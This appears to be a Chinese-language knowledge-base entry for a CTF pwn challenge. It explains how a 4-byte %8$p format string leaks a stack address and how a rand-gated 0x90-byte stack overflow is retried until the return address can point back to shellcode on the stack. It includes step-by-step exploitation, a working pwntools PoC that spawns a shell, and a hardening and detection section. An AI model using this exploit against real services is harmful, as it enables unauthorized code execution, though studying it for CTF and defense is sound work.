---
id: binary-pwn-format-string-4byte-stack-leak-rand-gated-ret2stack-shellcode
title: 4 字节格式化字符串只够 %8$p 泄栈 + 随机数门控的 0x90 读长栈溢出：写 shellcode 后返回到栈上地址
type: scenario
domain: binary
path: binary/pwn/format-string
technique: four-byte-format-leak-rand-gated-stack-overflow-ret2stack-shellcode
tags:
- pwn
- format-string
- stack-overflow
- shellcode
- ret2stack
- rand-gate
- ctf
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1161
  verified_at: '2026-12-13T14:01:52+08:00'
  notes: 已对照原文与图01-06核对：pwn2 的 output() 为 read(0,buf[4],4)+printf(buf)，input() 为 srand(time) 后 rand()%160 门控 read 长度（>144 置 0x90），exp 用 %8$p 泄栈、0x88 填充+p64(stack-0x90) 回跳栈上 shellcode；门控命中率 16/160 与反编译一致，原文 exp 未做重试已如实注明；栈可执行由原文 shellcode 回跳成立推定；未复测。
url: /docs/binary/pwn/format-string/binary-pwn-format-string-4byte-stack-leak-rand-gated-ret2stack-shellcode/
draft: false
kb_aliases:
- 4 字节格式串泄露栈地址
- '%8$p'
- luck number 门控
- rand()%160 读长度
- ret2stack shellcode
- 栈上 shellcode 回跳
---

## 一句话结论

当程序先 `read(0, buf4, 4); printf(buf4)` 只给一次 4 字节格式化字符串机会（恰好够写 `%8$p` 泄出一个栈地址），随后又把用户输入读进栈缓冲区、但读取长度取自 `rand()%160`（大于 144 时才放大为 0x90）时，可以逐次重连直到门控给出 0x90 字节：把 shellcode 填满到返回地址前的 0x88 字节，并把返回地址改成泄露栈地址附近的 shellcode 起点（如 `stack-0x90`），函数返回即执行 shellcode 拿 shell。

## 原理

- **4 字节格式串**：第一次读取只有 4 字节空间，长 payload 放不下；`%8$p` 正好 4 字节，最小值地泄露 printf 第 8 个变参槽（典型为指向调用栈的指针）。拿到该栈地址后，shellcode 就在同一栈帧的输入缓冲区里，只需按固定偏移（本例 `-0x90`）回推，不需要 libc/PIE 基址。
- **第二处读的“门控”**：`seed = rand() % 160; printf("ok,%d is your luck number\n", seed); if (seed > 144) seed = 0x90; read(0, buf, seed);`。缓冲区到返回地址需要 0x88 字节填充 + 8 字节地址 = 0x90；当 `seed ≤ 144` 时 read 长度就是 seed 本身（0–144），只有 `seed == 144`（读满 144 字节）或 `145–159`（被替换为 0x90）时才能完整覆盖返回地址，命中概率 16/160 = 10%。
- **为什么要重连**：seed 由每次新进程/新连接的 `rand()` 决定（未播种或按时间播种），失败后重连即可重新抽签；服务端会把 luck number 打印出来，可直接据此判断本轮是否满足 `luck == 144 || luck > 144`，不满足就断开重来。
- **为什么能执行栈上 shellcode**：该二进制无 NX（栈可执行）且第二处读的缓冲区布局中没有 canary（0x88 填充会直接覆盖到返回地址；若存在 canary 这版 payload 会先触发 `__stack_chk_fail`，此时需先泄 canary）。
- **为什么不需要 ROP**：shellcode 已由同一次 read 写入栈缓冲区起始处，只需把返回地址指回缓冲区（本例泄露栈值减 0x90），比布置 ret2libc 链更短。

## 触发条件

- 二进制同时存在：一次极短的格式化字符串机会（读取长度仅 4 字节左右，够写 `%K$p`）与一次可溢出的栈读取。
- 溢出读取的长度受伪随机数/业务条件限制，且可观察（打印 luck number）或可重试（每连接一个新进程）。
- 栈可执行（NX disabled）或无 canary，或有办法先泄露 canary/PIE 再复用。
- 泄露出的栈指针与输入缓冲区之间偏移固定（同一函数栈帧）。

## 利用步骤

1. 连接后先发送 `%8$p`（4 字节），从 `printf` 输出中解析出一个 `0x7f...`/`0x7ff...` 栈指针；若输出的槽位不是栈地址，换 `%6$p`–`%10$p` 逐个试。
2. 读取程序打印的 luck number：只有 `luck == 144` 或 `luck > 144`（被设为 0x90）时 0x90 字节才能完整落地；否则断开重连重新抽签（命中率约 10%）。
3. 计算 shellcode 起点偏移（本例 `stack - 0x90`），构造 `payload = asm(shellcraft.sh()).ljust(0x88, b'\x90') + p64(stack - 0x90)`。
4. 在同一连接内发送 payload，等待函数返回跳入栈上 shellcode；发送 `echo PWNED` 或读 flag 命令验证。
5. 若程序先打印 prompt 再读，注意 recvuntil 对齐；远程每次覆盖失败会断连，重来即可。

## PoC

```python
from pwn import *

context(os='linux', arch='amd64')
io = remote('target', 10004)          # 或 process('./pwn')

io.send(b'%8$p')                      # 4 字节格式串，泄露栈地址
io.recvuntil(b'you want to ask?\n')
stack = int(io.recv(14), 16)          # 泄露值格式按目标调整（可能 12/14 字符）
log.info('stack leak: %#x', stack)

# 检查 luck number：仅当 ==144 或 >144 时读长度为 0x90，否则重连
payload = asm(shellcraft.sh()).ljust(0x88, b'\x90') + p64(stack - 0x90)
io.send(payload)
io.interactive()
```

（`%8$p` 槽位、`stack-0x90` 偏移、luck 判定均为题目实测值；原文 exp 直接发送未做重试，按反编译的 `seed` 逻辑，仅 luck 满足条件时 0x90 字节才会完整写入。）

## 变体与关联

- 若第二次读取有 canary/开启 PIE：先用同一格式串一次泄 canary + PIE，再在溢出中回填 canary 并 ret2text/ret2libc，见 [[binary-pwn-format-string-canary-pie-leak-ret2text-backdoor]]。
- 若开 NX：把“返回到栈”改为返回到 `mprotect`/`jmp rsp` 滑板，或改走 ROP 链；栈上 shellcode 直接执行的前提必须确认 NX off。
- 变体：门控改成 `scanf` 长度、业务条件、时间窗口等，只要可观察/可重试，思路同为“重连抽到满足条件的长度”。
- 关联：[[binary-pwn-format-string-freehook-printf-stack-leak]]（printf 泄栈地址的另一入口）、[[ctf-pwn-shellcode-landing-jmp-rsp-repeat-padding-openat-sendfile]]（无栈地址泄露时的 jmp rsp 落点）。

## 检测与防御

- 编译/部署：开启 NX、Canary、PIE 与 Full RELRO，使“泄栈 + 回跳栈上 shellcode”同时失效；不要把 `printf(user_input)` 与可控长度 `read` 放在同一函数。
- 代码层：格式化输出用固定格式串；读取长度用常量并与缓冲区容量绑定，禁止用随机数/业务值决定 `read` 的 count。
- 检测：请求中出现 `%8$p` 等极短格式串探测；同一来源短时间大量“连接即断”的请求（门控重试特征）；进程栈上出现 shellcode 特征字节与 `execve` 系统调用。
